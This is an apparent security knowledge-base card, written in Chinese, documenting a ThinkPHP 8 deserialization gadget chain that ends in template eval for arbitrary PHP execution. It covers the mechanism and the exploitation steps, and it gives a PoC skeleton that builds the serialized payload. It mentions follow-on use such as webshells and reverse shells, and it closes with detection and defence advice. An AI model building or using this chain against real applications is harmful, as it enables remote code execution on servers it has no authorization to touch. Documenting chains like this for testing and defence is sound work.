---
id: web-php-deserialization-thinkphp8-resourceregister-validate-php-display-conststub-eval
title: ThinkPHP 8 反序列化链新 sink：ResourceRegister→Pivot→Validate::__call→view\driver\Php::display 模板 eval 任意代码执行（ConstStub 承载代码）
type: scenario
domain: web
path: web/php/deserialization
technique: thinkphp8-resourceregister-validate-php-display-conststub-eval
tags:
- php
- thinkphp
- deserialization
- pop-chain
- template
- eval
- rce
- arbitrary-code-execution
- symfony
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1114
  verified_at: '2026-12-13T03:51:29+08:00'
  notes: 已对照原文与图24/25核对：图24为Php::display源码eval(?>拼接content)且content为<?php system(calc);?>，图25弹计算器成功（页面自身报错但代码已执行）；PoC前半链ResourceRegister/Resource/Pivot/Validate与既有verified卡cookie-filtervalue链一致，差异sink为view\driver\Php::display模板eval、载体ConstStub，dedup_review理由成立（likely_duplicate但sink/载荷/危害不同）；原文未明确受影响版本区间（V8.0.3仅测试环境）不设versions；卡片无/比赛名
url: /docs/web/php/deserialization/web-php-deserialization-thinkphp8-resourceregister-validate-php-display-conststub-eval/
draft: false
kb_aliases:
- TP8 任意代码执行链
- ThinkPHP8 view driver Php display eval
- ResourceRegister Validate visible display
- ConstStub 模板注入
- Symfony VarDumper Stub __toString
- TP8 POP 链 eval sink
---

## 一句话结论

在已有 `ResourceRegister → Resource → Pivot(Model) → Validate::__call` 的 ThinkPHP 8 反序列化前半链上，把 `Validate::$type['visible']` 指向 `[think\view\driver\Php, 'display']`、把 `visible` 值设为承载 PHP 代码的 Symfony `ConstStub`，即可让 `Php::display()` 的模板 `eval('?>' . $content)` 执行任意 PHP 代码——sink 从“命令执行（Request::cookie/filterValue）”换成模板 eval，得到一条不依赖 `system/exec`、可在 `disable_functions` 环境下使用的 TP8 任意代码执行链。

## 原理

- **入口与前链复用 TP8 路由对象**：反序列化 `think\route\ResourceRegister` 后，其 `__destruct()` 调 `register()` → `$resource->parseGroupRule($rule)`；`Resource`（继承 `RuleGroup`/`Rule`）在 `option['var'][$val]` 为对象时，字符串拼接触发该对象的 `__toString()`，这里放使用 `Conversion` trait 的 `think\model\Pivot`。
- **Model 的 __toString 走向关系属性**：`Pivot` 的 `Conversion::__toString()` → `toJson()` → `toArray()`，遍历 `append` 后进入关系分支 `getRelationWith($key, ...)`，对 `relation[$key]` 调用 `$relation->visible($visible[$key])`。
- **Validate::__call 把方法名变成规则名**：`relation` 设为 `think\Validate`（没有 `visible` 方法），调用进入 `Validate::__call`；`__call` 以方法名 `visible` 作为规则名进入 `is($value, 'visible')`，而 `is()` 里 `isset($this->type[$rule])` 时执行 `call_user_func_array($this->type[$rule], [$value])`——`type` 完全可控。
- **新 sink：模板 eval**：`type['visible'] = [think\view\driver\Php, 'display']`，`display(string $content)` 的实现是 `$this->content = $content; eval('?>' . $this->content);`。传入的 `$value` 是 Symfony VarDumper 的 `ConstStub` 对象，其 `__toString()` 返回构造时写入的 `$value` 字符串（`<?php ... ?>`），于是模板 eval 直接执行攻击者 PHP 代码。
- **为什么比 filterValue 链更通用**：`eval` 是语言构造，不受 `disable_functions` 名单限制；载荷也不再局限于单参数函数调用，可执行任意 PHP（写文件、写内存马、反弹 shell）。代价是依赖 `symfony/var-dumper` 的 `Stub/ConstStub` 类存在（ThinkPHP 依赖树中通常存在）。
- **为什么能成立**：每一环都复用框架的合法语义（析构注册、字符串拼接、关系属性、`__call` 规则分发、`type` 可调用、模板驱动器 eval），没有任何类型或可调用白名单校验。

## 触发条件

- 目标为 ThinkPHP 8 应用（案例环境为 TP8），存在攻击者可控的 `unserialize` 入口且未设置 `allowed_classes` 白名单。
- 类文件齐全：`think\route\ResourceRegister/Resource/RuleGroup/Rule`、`think\model\Pivot`、`think\Validate`、`think\view\driver\Php`；classpath 中存在 `symfony/var-dumper`（提供 `Stub`/`ConstStub`）。
- `disable_functions` 未禁用必要函数（eval 不受限，但写文件等后续操作需对应函数可用）。
- 仅用于授权测试。

## 利用步骤

1. 确认 TP8 版本与可控 unserialize 入口（如 base64 解码后反序列化）。
2. 构造入口对象 `ResourceRegister`，`resource` 设为 `Resource`：`Rule::$rule` 含 `.` 以进入 `parseGroupRule` 的拼接分支，`option['var'][key] = new Pivot()` 触发 `__toString`，`rest` 字段按 TP8 实际实现补齐。
3. 构造 `Pivot`（`Model`）：设置 `append`、`relation = [key => new Validate()]`、`visible = [key => new ConstStub()]`；`ConstStub->value` 写入要执行的 PHP 代码（如 `<?php system('calc');?>`，实战换写文件/内存马）。
4. 构造 `Validate`：`type = ['visible' => [new \think\view\driver\Php(), 'display']]`。
5. 序列化后投递到 `unserialize` 入口；`ResourceRegister::__destruct` 触发整链，`Php::display` 对 ConstStub 的字符串值做模板 eval。
6. 验证：页面出现模板 eval 后的执行效果（案例弹计算器）；实战可写 webshell 或执行任意 PHP。

## PoC

关键结构与赋值（按原文 payload 精简，实际利用需按目标 TP8 小版本核对属性可见性与字段）：

```php
namespace Symfony\Component\VarDumper\Cloner { class Stub { public $value; } }
namespace Symfony\Component\VarDumper\Caster {
    class ConstStub extends \Symfony\Component\VarDumper\Cloner\Stub {}
}
namespace think\view\driver { class Php {} }   // display() 内 eval('?>'.$content)
namespace think {
    class Validate { protected $type = ['visible' => [\think\view\driver\Php::class, 'display']]; }
    abstract class Model { protected $append; protected $visible; private $relation; }
}
namespace think\model { class Pivot extends \think\Model {} }
namespace think\route {
    abstract class Rule { protected $name; protected $rule; protected $option; }
    class RuleGroup extends Rule {}
    class Resource extends RuleGroup { protected $rest; }
    class ResourceRegister { protected $resource; }
}

// 关键赋值：
// $register->resource = new Resource();
//   Resource::rule = 'a.b'（含点，驱动 parseGroupRule 拼接）
//   Resource::option = ['var' => ['a' => new Pivot()]]
// $pivot->append 形如 [key => [key]]，relation[key] = new Validate()
// $pivot->visible[key] = new ConstStub(); ConstStub::value = '<?php ...?>'
// Validate::type = ['visible' => [new Php(), 'display']]
echo base64_encode(serialize($register));
```

## 变体与关联

- 同入口、不同 sink 的 TP8 链：`Validate::__call → Request::cookie → filterValue → call_user_func` 命令执行见 [[web-php-deserialization-thinkphp8-resourceregister-pivot-validate-cookie-filtervalue-rce]]；走 `jsonValue/withAttr` 的另一变体见 [[web-php-deserialization-thinkphp8-resourceregister-pivot-jsonvalue-withattr-rce]]。本卡差异在最终 sink 换成 `view\driver\Php::display` 模板 eval，并使用 Symfony `ConstStub` 作为代码载体，属任意代码执行而非单命令。
- TP6 的 `Conversion/Attribute` 回调后链（`withAttr` 函数名当回调）见 [[web-php-deserialization-thinkphp6-conversion-toarray-withattr-callback-rce]]；本卡为 TP8 视图驱动 eval。
- 变体：`Php::display` 可换成其他接受字符串并 eval/include 的视图/模板驱动；ConstStub 可换成任何 `__toString` 返回可控字符串的对象。
- 边界：目标裁剪了路由类/视图驱动、`allowed_classes` 白名单、禁用 `unserialize` 或 WAF 拦截序列化串时链不成立；不同 TP8 小版本属性名可能变化。

## 检测与防御

- 检测：请求中出现 base64/urlencode 的 `O:…` 序列化串且含 `think\route\ResourceRegister`、`think\model\Pivot`、`think\Validate`、`think\view\driver\Php`、`Symfony\Component\VarDumper\Caster\ConstStub` 等类名；PHP 进程出现 `eval()` 执行与模板渲染异常调用栈。
- 防御：不将用户输入传入 `unserialize`；必须反序列化时使用 `allowed_classes` 白名单，排除 `ResourceRegister`/`Pivot`/`Validate`/视图驱动等对象；升级 ThinkPHP 8 到修复版本；WAF 拦截 `ResourceRegister`、`ConstStub` 等链特征串。
- 加固：模板驱动渲染内容只来自受信模板文件，禁止把可序列化对象/用户内容直接作为 `display` 的内容；`disable_functions` 不能替代对 eval 类 sink 的封堵。
